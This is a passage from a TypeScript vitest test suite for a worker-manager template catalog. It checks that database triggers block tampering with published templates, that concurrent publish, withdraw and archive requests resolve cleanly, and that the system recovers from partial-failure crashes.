import { afterEach, describe, expect, it } from 'vitest';
import {
  CURATOR_CHECKLIST_DEFINITIONS,
  provisionCatalogCurator,
  revokeCatalogCuratorAccess,
} from '../src/worker/services/catalog-curator-service';
import { upsertDiscoveredCatalogEntry } from '../src/worker/services/catalog-discovery-service';
import { evaluateCatalogRepository } from '../src/worker/services/catalog-evaluation-service';
import {
  buildCatalogTemplateBlueprintFromEvidence,
  evaluateTemplatePromotionEligibility,
  validateCatalogPromotionBlueprint,
} from '../src/worker/services/catalog-promotion-service';
import type {
  CatalogChecklistItemSubmission,
  CatalogCuratorPromotionDetailResponse,
  CatalogPromotionCandidateRecord,
  TemplateDetailResponse,
  TemplateListResponse,
} from '../src/types/api';
import { createTestEnv, registerTestUser } from './test-harness';

interface MockRepoSpec {
  commitSha: string;
  truncated?: boolean;
  files: Record<string, string>;
}

function createGithubMockFetch(
  repos: Record<string, MockRepoSpec>,
  requestedUrls?: string[]
): typeof fetch {
  return async (input) => {
    const rawUrl =
      typeof input === 'string' ? input : input instanceof URL ? input.toString() : input.url;
    requestedUrls?.push(rawUrl);
    const url = new URL(rawUrl);

    if (url.hostname !== 'api.github.com') {
      return new Response(JSON.stringify({ error: 'Unexpected host' }), { status: 404 });
    }

    const commitMatch = url.pathname.match(/^\/repos\/([^/]+\/[^/]+)\/commits\/(.+)$/);
    if (commitMatch) {
      const spec = repos[commitMatch[1]];
      if (!spec) return new Response(JSON.stringify({ message: 'Not Found' }), { status: 404 });
      return new Response(JSON.stringify({ sha: spec.commitSha }), {
        status: 200,
        headers: { 'Content-Type': 'application/json', 'x-ratelimit-remaining': '50' },
      });
    }

    const treeMatch = url.pathname.match(/^\/repos\/([^/]+\/[^/]+)\/git\/trees\/(.+)$/);
    if (treeMatch) {
      const spec = repos[treeMatch[1]];
      if (!spec) return new Response(JSON.stringify({ message: 'Not Found' }), { status: 404 });
      return new Response(
        JSON.stringify({
          sha: spec.commitSha,
          truncated: Boolean(spec.truncated),
          tree: Object.keys(spec.files).map((p) => ({
            path: p,
            type: 'blob',
            size: Buffer.byteLength(spec.files[p], 'utf8'),
          })),
        }),
        {
          status: 200,
          headers: { 'Content-Type': 'application/json', 'x-ratelimit-remaining': '50' },
        }
      );
    }

    const contentMatch = url.pathname.match(/^\/repos\/([^/]+\/[^/]+)\/contents\/(.+)$/);
    if (contentMatch) {
      const spec = repos[contentMatch[1]];
      const filePath = decodeURIComponent(contentMatch[2]);
      if (!spec) return new Response(JSON.stringify({ message: 'Not Found' }), { status: 404 });
      const content = spec.files[filePath];
      if (content === undefined) {
        return new Response(JSON.stringify({ message: 'Not Found' }), { status: 404 });
      }
      return new Response(
        JSON.stringify({
          type: 'file',
          path: filePath,
          size: Buffer.byteLength(content, 'utf8'),
          encoding: 'base64',
          content: Buffer.from(content, 'utf8').toString('base64'),
        }),
        {
          status: 200,
          headers: { 'Content-Type': 'application/json', 'x-ratelimit-remaining': '50' },
        }
      );
    }

    return new Response(JSON.stringify({ message: 'Not Found' }), { status: 404 });
  };
}

function authHeaders(sessionToken: string, csrfToken: string): Record<string, string> {
  return {
    Cookie: `wm_session=${sessionToken}`,
    'X-CSRF-Token': csrfToken,
    'Content-Type': 'application/json',
  };
}

function buildPassingChecklist(): CatalogChecklistItemSubmission[] {
  return CURATOR_CHECKLIST_DEFINITIONS.map((def) => ({
    key: def.key,
    title: def.title,
    status: 'passed',
    notes: `Verified ${def.key} against pinned commit static evidence.`,
  }));
}

async function markEmailVerified(
  ctx: ReturnType<typeof createTestEnv>,
  userId: string
): Promise<void> {
  await ctx.env.DB.prepare(
    `UPDATE users SET email_verified = 1, email_verified_at = ? WHERE id = ?`
  )
    .bind(new Date().toISOString(), userId)
    .run();
}

async function setupVerifiedCurator(
  ctx: ReturnType<typeof createTestEnv>,
  email: string,
  fullName: string,
  organizationName: string
) {
  const user = await registerTestUser(ctx.app, ctx.env, {
    email,
    fullName,
    organizationName,
  });
  await markEmailVerified(ctx, user.user.id);
  await provisionCatalogCurator(ctx.env, {
    userId: user.user.id,
    provisionedBy: 'closeout-test',
    notes: 'Closeout audit curator',
  });
  return user;
}

async function approveRepo(params: {
  ctx: ReturnType<typeof createTestEnv>;
  curator: { sessionToken: string; csrfToken: string };
  repoId: string;
  commitSha: string;
  evaluationRunId: string;
  publicSummary?: string;
}) {
  const res = await params.ctx.app.fetch(
    new Request(
      `https://test.worker-manager.local/api/catalog/curator/repositories/${params.repoId}/verification`,
      {
        method: 'POST',
        headers: authHeaders(params.curator.sessionToken, params.curator.csrfToken),
        body: JSON.stringify({
          decision: 'approved',
          evaluationRunId: params.evaluationRunId,
          expectedCommitSha: params.commitSha,
          checklist: buildPassingChecklist(),
          publicSummary:
            params.publicSummary || 'Curator verified clean static Worker module.',
          privateNotes: 'CONFIDENTIAL_CURATOR_NOTE_SECRET_INTERNAL_ONLY',
        }),
      }
    ),
    params.ctx.env
  );
  expect(res.status).toBe(201);
  return (await res.json()) as { verification: { id: string } };
}

async function createCandidate(params: {
  ctx: ReturnType<typeof createTestEnv>;
  curator: { sessionToken: string; csrfToken: string };
  repoId: string;
  templateName?: string;
  changelog?: string;
}) {
  const res = await params.ctx.app.fetch(
    new Request(
      `https://test.worker-manager.local/api/catalog/curator/repositories/${params.repoId}/promotion-candidates`,
      {
        method: 'POST',
        headers: authHeaders(params.curator.sessionToken, params.curator.csrfToken),
        body: JSON.stringify({
          ...(params.templateName ? { templateName: params.templateName } : {}),
          ...(params.changelog ? { changelog: params.changelog } : {}),
        }),
      }
    ),
    params.ctx.env
  );
  expect(res.status).toBe(201);
  return (await res.json()) as { candidate: CatalogPromotionCandidateRecord };
}

describe('Phase D — Final Integrity, Concurrency, Recovery & Security Closeout', () => {
  const cleanups: Array<() => void> = [];

  afterEach(() => {
    while (cleanups.length > 0) {
      cleanups.pop()?.();
    }
  });

  it('1. enforces database-level published template/version immutability, archive protection, and parent repository cascade survival', async () => {
    const commit1 = '1111aaaa1111aaaa1111aaaa1111aaaa1111aaaa';
    const commit2 = '2222bbbb2222bbbb2222bbbb2222bbbb2222bbbb';
    const repoMap: Record<string, MockRepoSpec> = {
      'cloudflare/immutable-starter': {
        commitSha: commit1,
        files: {
          'wrangler.toml': `name = "immutable-starter"\nmain = "src/index.ts"\ncompatibility_date = "2026-01-01"\n`,
          'package.json': JSON.stringify({ name: 'immutable-starter', license: 'MIT' }),
          LICENSE: 'MIT License',
          'src/index.ts': `export default { async fetch() { return new Response("v1"); } };`,
        },
      },
    };
    const ctx = createTestEnv(createGithubMockFetch(repoMap));
    cleanups.push(ctx.cleanup);

    const curator = await setupVerifiedCurator(ctx, 'curator-db@example.com', 'DB Curator', 'Curator Org');
    const repo = await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'github:org:cloudflare',
      repoFullName: 'cloudflare/immutable-starter',
      isOfficialCloudflare: true,
      latestCommitSha: commit1,
      licenseSpdx: 'MIT',
      licenseName: 'MIT License',
    });
    const eval1 = await evaluateCatalogRepository(ctx.env, repo.id);
    const { verification: verif1 } = await approveRepo({
      ctx,
      curator,
      repoId: repo.id,
      commitSha: commit1,
      evaluationRunId: eval1.id,
    });
    const { candidate: cand1 } = await createCandidate({ ctx, curator, repoId: repo.id });

    const pubRes = await ctx.app.fetch(
      new Request(`https://test.worker-manager.local/api/catalog/curator/promotion-candidates/${cand1.id}/review`, {
        method: 'POST',
        headers: authHeaders(curator.sessionToken, curator.csrfToken),
        body: JSON.stringify({ action: 'publish' }),
      }),
      ctx.env
    );
    expect(pubRes.status).toBe(200);
    const published1 = (await pubRes.json()) as { template: { id: string }; version: { id: string } };
    const templateId = published1.template.id;
    const v1Id = published1.version.id;

    // 1.1 Direct SQL UPDATE against published template metadata/provenance/version pointers -> MUST ABORT
    await expect(
      ctx.env.DB.prepare(`UPDATE application_templates SET name = 'Tampered Name' WHERE id = ?`)
        .bind(templateId)
        .run()
    ).rejects.toThrow(/immutable/i);

    await expect(
      ctx.env.DB.prepare(`UPDATE application_templates SET slug = 'tampered-slug' WHERE id = ?`)
        .bind(templateId)
        .run()
    ).rejects.toThrow(/immutable/i);

    await expect(
      ctx.env.DB.prepare(`UPDATE application_templates SET latest_source_commit_sha = NULL WHERE id = ?`)
        .bind(templateId)
        .run()
    ).rejects.toThrow(/immutable/i);

    await expect(
      ctx.env.DB.prepare(`UPDATE application_templates SET latest_version_number = 99 WHERE id = ?`)
        .bind(templateId)
        .run()
    ).rejects.toThrow(/immutable/i);

    await expect(
      ctx.env.DB.prepare(`UPDATE application_templates SET catalog_repository_id = NULL WHERE id = ?`)
        .bind(templateId)
        .run()
    ).rejects.toThrow(/immutable/i);

    // 1.2 Direct SQL DELETE against published template -> MUST ABORT
    await expect(
      ctx.env.DB.prepare(`DELETE FROM application_templates WHERE id = ?`).bind(templateId).run()
    ).rejects.toThrow(/cannot be deleted/i);

    // 1.3 Direct SQL UPDATE against published version contents/provenance -> MUST ABORT
    await expect(
      ctx.env.DB.prepare(`UPDATE application_template_versions SET blueprint_json = '{}' WHERE id = ?`)
        .bind(v1Id)
        .run()
    ).rejects.toThrow(/immutable/i);

    await expect(
      ctx.env.DB.prepare(`UPDATE application_template_versions SET source_commit_sha = 'deadbeef' WHERE id = ?`)
        .bind(v1Id)
        .run()
    ).rejects.toThrow(/immutable/i);

    await expect(
      ctx.env.DB.prepare(`UPDATE application_template_versions SET catalog_repository_id = NULL WHERE id = ?`)
        .bind(v1Id)
        .run()
    ).rejects.toThrow(/immutable/i);

    // 1.4 Direct SQL DELETE against published version -> MUST ABORT
    await expect(
      ctx.env.DB.prepare(`DELETE FROM application_template_versions WHERE id = ?`).bind(v1Id).run()
    ).rejects.toThrow(/cannot be deleted/i);

    // 1.5 Direct SQL tampering on candidate & promotion event history -> MUST ABORT
    await expect(
      ctx.env.DB.prepare(`UPDATE catalog_template_promotion_candidates SET review_notes = 'hacked' WHERE id = ?`)
        .bind(cand1.id)
        .run()
    ).rejects.toThrow(/immutable/i);

    await expect(
      ctx.env.DB.prepare(`DELETE FROM catalog_template_promotion_candidates WHERE id = ?`).bind(cand1.id).run()
    ).rejects.toThrow(/cannot be deleted/i);

    const evt = await ctx.env.DB.prepare(
      `SELECT id FROM catalog_template_promotion_events WHERE candidate_id = ? LIMIT 1`
    )
      .bind(cand1.id)
      .first<{ id: string }>();
    expect(evt).toBeTruthy();

    await expect(
      ctx.env.DB.prepare(`UPDATE catalog_template_promotion_events SET summary = 'edited' WHERE id = ?`)
        .bind(evt!.id)
        .run()
    ).rejects.toThrow(/immutable/i);

    await expect(
      ctx.env.DB.prepare(`DELETE FROM catalog_template_promotion_events WHERE id = ?`).bind(evt!.id).run()
    ).rejects.toThrow(/cannot be deleted/i);

    // 1.6 Controlled archive & restore preserves historical v1 and blocks direct edits/new versions while archived
    const archiveRes = await ctx.app.fetch(
      new Request(`https://test.worker-manager.local/api/catalog/curator/templates/${templateId}/archive`, {
        method: 'POST',
        headers: authHeaders(curator.sessionToken, curator.csrfToken),
        body: JSON.stringify({ archived: true }),
      }),
      ctx.env
    );
    expect(archiveRes.status).toBe(200);

    // Direct metadata edit while archived -> MUST ABORT
    await expect(
      ctx.env.DB.prepare(`UPDATE application_templates SET name = 'Edited While Archived' WHERE id = ?`)
        .bind(templateId)
        .run()
    ).rejects.toThrow(/immutable/i);

    // Advance commit2 & approve + create candidate while template is archived
    repoMap['cloudflare/immutable-starter'].commitSha = commit2;
    repoMap['cloudflare/immutable-starter'].files['src/index.ts'] =
      `export default { async fetch() { return new Response("v2"); } };`;
    await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'github:org:cloudflare',
      repoFullName: 'cloudflare/immutable-starter',
      isOfficialCloudflare: true,
      latestCommitSha: commit2,
      licenseSpdx: 'MIT',
      licenseName: 'MIT License',
    });
    const eval2 = await evaluateCatalogRepository(ctx.env, repo.id);
    const { verification: verif2 } = await approveRepo({
      ctx,
      curator,
      repoId: repo.id,
      commitSha: commit2,
      evaluationRunId: eval2.id,
    });
    const { candidate: cand2 } = await createCandidate({
      ctx,
      curator,
      repoId: repo.id,
      changelog: 'v2 upgrade',
    });
    expect(cand2.promotionMode).toBe('new_version');
    expect(cand2.targetTemplateId).toBe(templateId);

    // Attempting to mutate target_template_id on cand2 -> MUST ABORT
    await expect(
      ctx.env.DB.prepare(`UPDATE catalog_template_promotion_candidates SET target_template_id = NULL WHERE id = ?`)
        .bind(cand2.id)
        .run()
    ).rejects.toThrow(/immutable/i);

    // Attempting to publish v2 while template is archived -> 409 TARGET_TEMPLATE_ARCHIVED AND DB trigger blocks direct SQL insert
    const pubWhileArchived = await ctx.app.fetch(
      new Request(`https://test.worker-manager.local/api/catalog/curator/promotion-candidates/${cand2.id}/review`, {
        method: 'POST',
        headers: authHeaders(curator.sessionToken, curator.csrfToken),
        body: JSON.stringify({ action: 'publish' }),
      }),
      ctx.env
    );
    expect(pubWhileArchived.status).toBe(409);
    const archivedErr = (await pubWhileArchived.json()) as { code?: string };
    expect(archivedErr.code).toBe('TARGET_TEMPLATE_ARCHIVED');

    // Direct SQL INSERT of v2 while template is archived -> MUST ABORT
    await expect(
      ctx.env.DB.prepare(
        `INSERT INTO application_template_versions (
           id, template_id, organization_id, version_number, changelog,
           compatibility_requirements_json, blueprint_json, validation_json,
           checksum_sha256, is_published, published_by, published_at, created_at,
           catalog_repository_id, source_commit_sha, evaluation_run_id,
           verification_id, promotion_candidate_id, policy_version,
           validator_version, build_classification, external_dependencies_json
         ) VALUES ('v2-hack', ?, NULL, 2, 'v2', '{}', '{}', '{}', 'abc', 1, ?, ?, ?, ?, ?, ?, ?, ?, 'p', 'v', 'clareos_module_ready', '[]')`
      )
        .bind(
          templateId,
          curator.user.id,
          new Date().toISOString(),
          new Date().toISOString(),
          repo.id,
          commit2,
          eval2.id,
          verif2.id,
          cand2.id
        )
        .run()
    ).rejects.toThrow(/archived/i);

    // Restore template -> legitimate new_version v2 succeeds cleanly while v1 stays immutable
    const restoreRes = await ctx.app.fetch(
      new Request(`https://test.worker-manager.local/api/catalog/curator/templates/${templateId}/archive`, {
        method: 'POST',
        headers: authHeaders(curator.sessionToken, curator.csrfToken),
        body: JSON.stringify({ archived: false }),
      }),
      ctx.env
    );
    expect(restoreRes.status).toBe(200);

    const pub2Res = await ctx.app.fetch(
      new Request(`https://test.worker-manager.local/api/catalog/curator/promotion-candidates/${cand2.id}/review`, {
        method: 'POST',
        headers: authHeaders(curator.sessionToken, curator.csrfToken),
        body: JSON.stringify({ action: 'publish' }),
      }),
      ctx.env
    );
    expect(pub2Res.status).toBe(200);
    const published2 = (await pub2Res.json()) as { version: { id: string; versionNumber: number } };
    expect(published2.version.versionNumber).toBe(2);

    // v1 still untouched and immutable
    const v1After = await ctx.env.DB.prepare(
      `SELECT source_commit_sha, verification_id FROM application_template_versions WHERE id = ?`
    )
      .bind(v1Id)
      .first<{ source_commit_sha: string; verification_id: string }>();
    expect(v1After?.source_commit_sha).toBe(commit1);
    expect(v1After?.verification_id).toBe(verif1.id);

    // 1.7 Parent catalog_repositories DELETE cascades child catalog audit/candidate/eval rows cleanly
    // while ON DELETE SET NULL preserves the published template and its immutable versions!
    await ctx.env.DB.prepare(`DELETE FROM catalog_repositories WHERE id = ?`).bind(repo.id).run();

    const remainingCandidates = await ctx.env.DB.prepare(
      `SELECT COUNT(*) AS cnt FROM catalog_template_promotion_candidates WHERE catalog_repository_id = ?`
    )
      .bind(repo.id)
      .first<{ cnt: number }>();
    const remainingEvents = await ctx.env.DB.prepare(
      `SELECT COUNT(*) AS cnt FROM catalog_template_promotion_events WHERE catalog_repository_id = ?`
    )
      .bind(repo.id)
      .first<{ cnt: number }>();
    expect(Number(remainingCandidates?.cnt ?? -1)).toBe(0);
    expect(Number(remainingEvents?.cnt ?? -1)).toBe(0);

    const survivingTpl = await ctx.env.DB.prepare(
      `SELECT id, catalog_repository_id, catalog_repo_full_name, latest_source_commit_sha, latest_version_number
       FROM application_templates WHERE id = ?`
    )
      .bind(templateId)
      .first<{
        id: string;
        catalog_repository_id: string | null;
        catalog_repo_full_name: string;
        latest_source_commit_sha: string;
        latest_version_number: number;
      }>();
    expect(survivingTpl?.id).toBe(templateId);
    expect(survivingTpl?.catalog_repository_id).toBeNull();
    expect(survivingTpl?.catalog_repo_full_name).toBe('cloudflare/immutable-starter');
    expect(survivingTpl?.latest_source_commit_sha).toBe(commit2);
    expect(survivingTpl?.latest_version_number).toBe(2);

    const survivingVersions = await ctx.env.DB.prepare(
      `SELECT version_number, catalog_repository_id, source_commit_sha
       FROM application_template_versions WHERE template_id = ? ORDER BY version_number ASC`
    )
      .bind(templateId)
      .all<{ version_number: number; catalog_repository_id: string | null; source_commit_sha: string }>();
    expect(survivingVersions.results).toHaveLength(2);
    expect(survivingVersions.results[0].catalog_repository_id).toBeNull();
    expect(survivingVersions.results[0].source_commit_sha).toBe(commit1);
    expect(survivingVersions.results[1].source_commit_sha).toBe(commit2);
  });

  it('2. enforces publication concurrency safety, deterministic conflicts, idempotency replay, and archive/withdraw race protection', async () => {
    const commit1 = 'aaaa5555aaaa5555aaaa5555aaaa5555aaaa5555';
    const commit2 = 'bbbb6666bbbb6666bbbb6666bbbb6666bbbb6666';
    const repoMap: Record<string, MockRepoSpec> = {
      'cloudflare/race-worker': {
        commitSha: commit1,
        files: {
          'wrangler.toml': `name = "race-worker"\nmain = "src/index.ts"\ncompatibility_date = "2026-01-01"\n`,
          'package.json': JSON.stringify({ name: 'race-worker', license: 'MIT' }),
          LICENSE: 'MIT License',
          'src/index.ts': `export default { async fetch() { return new Response("race-v1"); } };`,
        },
      },
      'cloudflare/withdraw-race': {
        commitSha: commit1,
        files: {
          'wrangler.toml': `name = "withdraw-race"\nmain = "src/index.ts"\ncompatibility_date = "2026-01-01"\n`,
          'package.json': JSON.stringify({ name: 'withdraw-race', license: 'MIT' }),
          LICENSE: 'MIT License',
          'src/index.ts': `export default { async fetch() { return new Response("w"); } };`,
        },
      },
    };
    const ctx = createTestEnv(createGithubMockFetch(repoMap));
    cleanups.push(ctx.cleanup);

    const curator1 = await setupVerifiedCurator(ctx, 'c1-race@example.com', 'Curator One', 'Org 1');
    const curator2 = await setupVerifiedCurator(ctx, 'c2-race@example.com', 'Curator Two', 'Org 2');

    // 2.1 Concurrent publish by two curators without idempotencyKey -> 1 succeeds (200), 1 fails (409)
    const repo1 = await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'github:org:cloudflare',
      repoFullName: 'cloudflare/race-worker',
      latestCommitSha: commit1,
      licenseSpdx: 'MIT',
    });
    const eval1 = await evaluateCatalogRepository(ctx.env, repo1.id);
    await approveRepo({ ctx, curator: curator1, repoId: repo1.id, commitSha: commit1, evaluationRunId: eval1.id });
    const { candidate: cand1 } = await createCandidate({ ctx, curator: curator1, repoId: repo1.id });

    const [r1, r2] = await Promise.all([
      ctx.app.fetch(
        new Request(`https://test.worker-manager.local/api/catalog/curator/promotion-candidates/${cand1.id}/review`, {
          method: 'POST',
          headers: authHeaders(curator1.sessionToken, curator1.csrfToken),
          body: JSON.stringify({ action: 'publish' }),
        }),
        ctx.env
      ),
      ctx.app.fetch(
        new Request(`https://test.worker-manager.local/api/catalog/curator/promotion-candidates/${cand1.id}/review`, {
          method: 'POST',
          headers: authHeaders(curator2.sessionToken, curator2.csrfToken),
          body: JSON.stringify({ action: 'publish' }),
        }),
        ctx.env
      ),
    ]);
    const statuses = [r1.status, r2.status].sort();
    expect(statuses).toEqual([200, 409]);

    const loserPayload = (r1.status === 409 ? await r1.json() : await r2.json()) as { code?: string };
    expect(['ALREADY_PUBLISHED', 'PUBLISH_CONFLICT']).toContain(loserPayload.code);

    const winnerPayload = (r1.status === 200 ? await r1.json() : await r2.json()) as {
      template: { id: string };
      version: { id: string };
    };

    // Duplicate publish without matching idempotencyKey -> 409 ALREADY_PUBLISHED
    const dupRes = await ctx.app.fetch(
      new Request(`https://test.worker-manager.local/api/catalog/curator/promotion-candidates/${cand1.id}/review`, {
        method: 'POST',
        headers: authHeaders(curator1.sessionToken, curator1.csrfToken),
        body: JSON.stringify({ action: 'publish' }),
      }),
      ctx.env
    );
    expect(dupRes.status).toBe(409);
    expect(((await dupRes.json()) as { code?: string }).code).toBe('ALREADY_PUBLISHED');

    // 2.2 Timeout / lost-response retry WITH idempotencyKey -> returns 200 idempotentReplay: true with same template/version
    repoMap['cloudflare/race-worker'].commitSha = commit2;
    repoMap['cloudflare/race-worker'].files['src/index.ts'] =
      `export default { async fetch() { return new Response("race-v2"); } };`;
    await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'github:org:cloudflare',
      repoFullName: 'cloudflare/race-worker',
      latestCommitSha: commit2,
      licenseSpdx: 'MIT',
    });
    const eval2 = await evaluateCatalogRepository(ctx.env, repo1.id);
    await approveRepo({ ctx, curator: curator1, repoId: repo1.id, commitSha: commit2, evaluationRunId: eval2.id });
    const { candidate: cand2 } = await createCandidate({ ctx, curator: curator1, repoId: repo1.id });

    const idemKey = 'idem-publish-retry-key-0001';
    const [idemA, idemB] = await Promise.all([
      ctx.app.fetch(
        new Request(`https://test.worker-manager.local/api/catalog/curator/promotion-candidates/${cand2.id}/review`, {
          method: 'POST',
          headers: authHeaders(curator1.sessionToken, curator1.csrfToken),
          body: JSON.stringify({ action: 'publish', idempotencyKey: idemKey }),
        }),
        ctx.env
      ),
      ctx.app.fetch(
        new Request(`https://test.worker-manager.local/api/catalog/curator/promotion-candidates/${cand2.id}/review`, {
          method: 'POST',
          headers: authHeaders(curator1.sessionToken, curator1.csrfToken),
          body: JSON.stringify({ action: 'publish', idempotencyKey: idemKey }),
        }),
        ctx.env
      ),
    ]);
    expect(idemA.status).toBe(200);
    expect(idemB.status).toBe(200);

    // Explicit sequential retry after response loss
    const retryRes = await ctx.app.fetch(
      new Request(`https://test.worker-manager.local/api/catalog/curator/promotion-candidates/${cand2.id}/review`, {
        method: 'POST',
        headers: authHeaders(curator1.sessionToken, curator1.csrfToken),
        body: JSON.stringify({ action: 'publish', idempotencyKey: idemKey }),
      }),
      ctx.env
    );
    expect(retryRes.status).toBe(200);
    const retryBody = (await retryRes.json()) as {
      idempotentReplay?: boolean;
      version: { id: string; versionNumber: number };
    };
    expect(retryBody.idempotentReplay).toBe(true);
    expect(retryBody.version.versionNumber).toBe(2);

    // Verify strictly 2 versions total and 1 published event for cand2
    const versionCount = await ctx.env.DB.prepare(
      `SELECT COUNT(*) AS cnt FROM application_template_versions WHERE template_id = ?`
    )
      .bind(winnerPayload.template.id)
      .first<{ cnt: number }>();
    expect(Number(versionCount?.cnt)).toBe(2);

    const cand2PubEvents = await ctx.env.DB.prepare(
      `SELECT COUNT(*) AS cnt FROM catalog_template_promotion_events WHERE candidate_id = ? AND event_type = 'candidate_published'`
    )
      .bind(cand2.id)
      .first<{ cnt: number }>();
    expect(Number(cand2PubEvents?.cnt)).toBe(1);

    // 2.3 Concurrent archive vs publish OR withdraw vs publish leaves DB in strictly valid state with zero orphan versions/events
    const repo2 = await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'github:org:cloudflare',
      repoFullName: 'cloudflare/withdraw-race',
      latestCommitSha: commit1,
      licenseSpdx: 'MIT',
    });
    const evalW = await evaluateCatalogRepository(ctx.env, repo2.id);
    await approveRepo({ ctx, curator: curator1, repoId: repo2.id, commitSha: commit1, evaluationRunId: evalW.id });
    const { candidate: candW } = await createCandidate({ ctx, curator: curator1, repoId: repo2.id });

    const [pubW, withdrawW] = await Promise.all([
      ctx.app.fetch(
        new Request(`https://test.worker-manager.local/api/catalog/curator/promotion-candidates/${candW.id}/review`, {
          method: 'POST',
          headers: authHeaders(curator1.sessionToken, curator1.csrfToken),
          body: JSON.stringify({ action: 'publish' }),
        }),
        ctx.env
      ),
      ctx.app.fetch(
        new Request(`https://test.worker-manager.local/api/catalog/curator/promotion-candidates/${candW.id}/review`, {
          method: 'POST',
          headers: authHeaders(curator2.sessionToken, curator2.csrfToken),
          body: JSON.stringify({ action: 'withdraw', reason: 'Concurrent withdrawal test' }),
        }),
        ctx.env
      ),
    ]);
    expect([pubW.status, withdrawW.status].sort()).toEqual([200, 409]);

    const finalCandW = await ctx.env.DB.prepare(
      `SELECT lifecycle_status FROM catalog_template_promotion_candidates WHERE id = ?`
    )
      .bind(candW.id)
      .first<{ lifecycle_status: string }>();
    expect(['published', 'withdrawn']).toContain(finalCandW?.lifecycle_status);

    // Events table must NEVER record both candidate_published and candidate_withdrawn
    const terminalEvents = await ctx.env.DB.prepare(
      `SELECT event_type, to_status FROM catalog_template_promotion_events
       WHERE candidate_id = ? AND event_type IN ('candidate_published', 'candidate_withdrawn')`
    )
      .bind(candW.id)
      .all<{ event_type: string; to_status: string }>();
    expect(terminalEvents.results).toHaveLength(1);
    expect(terminalEvents.results[0].to_status).toBe(finalCandW?.lifecycle_status);

    // Concurrent archive vs publish on v3 of race-worker
    const commit3 = 'cccc7777cccc7777cccc7777cccc7777cccc7777';
    repoMap['cloudflare/race-worker'].commitSha = commit3;
    repoMap['cloudflare/race-worker'].files['src/index.ts'] =
      `export default { async fetch() { return new Response("race-v3"); } };`;
    await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'github:org:cloudflare',
      repoFullName: 'cloudflare/race-worker',
      latestCommitSha: commit3,
      licenseSpdx: 'MIT',
    });
    const eval3 = await evaluateCatalogRepository(ctx.env, repo1.id);
    await approveRepo({ ctx, curator: curator1, repoId: repo1.id, commitSha: commit3, evaluationRunId: eval3.id });
    const { candidate: cand3 } = await createCandidate({ ctx, curator: curator1, repoId: repo1.id });

    const [archiveR3, publishR3] = await Promise.all([
      ctx.app.fetch(
        new Request(`https://test.worker-manager.local/api/catalog/curator/templates/${winnerPayload.template.id}/archive`, {
          method: 'POST',
          headers: authHeaders(curator1.sessionToken, curator1.csrfToken),
          body: JSON.stringify({ archived: true }),
        }),
        ctx.env
      ),
      ctx.app.fetch(
        new Request(`https://test.worker-manager.local/api/catalog/curator/promotion-candidates/${cand3.id}/review`, {
          method: 'POST',
          headers: authHeaders(curator2.sessionToken, curator2.csrfToken),
          body: JSON.stringify({ action: 'publish' }),
        }),
        ctx.env
      ),
    ]);
    expect(archiveR3.status).toBe(200);
    expect([200, 409]).toContain(publishR3.status);
    if (publishR3.status === 409) {
      // Archived first -> v3 must NOT have been inserted
      const vCountAfter = await ctx.env.DB.prepare(
        `SELECT COUNT(*) AS cnt FROM application_template_versions WHERE template_id = ?`
      )
        .bind(winnerPayload.template.id)
        .first<{ cnt: number }>();
      expect(Number(vCountAfter?.cnt)).toBe(2);
    }
  });

  it('3. recovers cleanly from partial-failure crashes without orphaned templates or duplicate versions and handles audit log faults safely', async () => {
    const commit1 = 'dddd8888dddd8888dddd8888dddd8888dddd8888';
    const commit2 = 'eeee9999eeee9999eeee9999eeee9999eeee9999';
    const repoMap: Record<string, MockRepoSpec> = {
      'cloudflare/partial-recover': {
        commitSha: commit1,
        files: {
          'wrangler.toml': `name = "partial-recover"\nmain = "src/index.ts"\ncompatibility_date = "2026-01-01"\n`,
          'package.json': JSON.stringify({ name: 'partial-recover', license: 'MIT' }),
          LICENSE: 'MIT License',
          'src/index.ts': `export default { async fetch() { return new Response("recover-v1"); } };`,
        },
      },
      'cloudflare/unbacked-recover': {
        commitSha: commit1,
        files: {
          'wrangler.toml': `name = "unbacked-recover"\nmain = "src/index.ts"\ncompatibility_date = "2026-01-01"\n`,
          'package.json': JSON.stringify({ name: 'unbacked-recover', license: 'MIT' }),
          LICENSE: 'MIT License',
          'src/index.ts': `export default { async fetch() { return new Response("unbacked-v1"); } };`,
        },
      },
    };
    const ctx = createTestEnv(createGithubMockFetch(repoMap));
    cleanups.push(ctx.cleanup);

    const curator = await setupVerifiedCurator(ctx, 'curator-rec@example.com', 'Recovery Curator', 'Recovery Org');
    const tenant = await registerTestUser(ctx.app, ctx.env, {
      email: 'tenant-rec@example.com',
      fullName: 'Tenant Reader',
      organizationName: 'Tenant Reader Org',
    });
    await markEmailVerified(ctx, tenant.user.id);

    // Case A: Simulated non-atomic partial failure where application_templates + v1 committed,
    // but candidate status update did not commit (remained ready_for_review).
    const repoA = await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'github:org:cloudflare',
      repoFullName: 'cloudflare/partial-recover',
      latestCommitSha: commit1,
      licenseSpdx: 'MIT',
    });
    const evalA1 = await evaluateCatalogRepository(ctx.env, repoA.id);
    const { verification: verA1 } = await approveRepo({
      ctx,
      curator,
      repoId: repoA.id,
      commitSha: commit1,
      evaluationRunId: evalA1.id,
    });
    const { candidate: candA1 } = await createCandidate({ ctx, curator, repoId: repoA.id });

    const preTplId = 'tpl-partial-case-a';
    const preVerId = 'ver-partial-case-a';
    const now = new Date().toISOString();
    await ctx.env.DB.prepare(
      `INSERT INTO application_templates (
         id, organization_id, source_type, slug, name, description,
         category, application_type, status, source_project_id,
         catalog_repository_id, catalog_repo_full_name, catalog_subdir_path,
         latest_source_commit_sha, latest_evaluation_run_id, latest_verification_id,
         promotion_candidate_id, build_classification,
         latest_version_number, latest_version_id, preview_compatible,
         created_by, updated_by, created_at, updated_at
       ) VALUES (?, NULL, 'platform_catalog', 'partial-recover', 'partial-recover', 'desc',
         'api', 'worker-api', 'published', NULL, ?, ?, '', ?, ?, ?, ?, ?, 1, ?, 1, ?, ?, ?, ?)`
    )
      .bind(
        preTplId,
        repoA.id,
        'cloudflare/partial-recover',
        commit1,
        evalA1.id,
        verA1.id,
        candA1.id,
        candA1.buildClassification,
        preVerId,
        curator.user.id,
        curator.user.id,
        now,
        now
      )
      .run();

    await ctx.env.DB.prepare(
      `INSERT INTO application_template_versions (
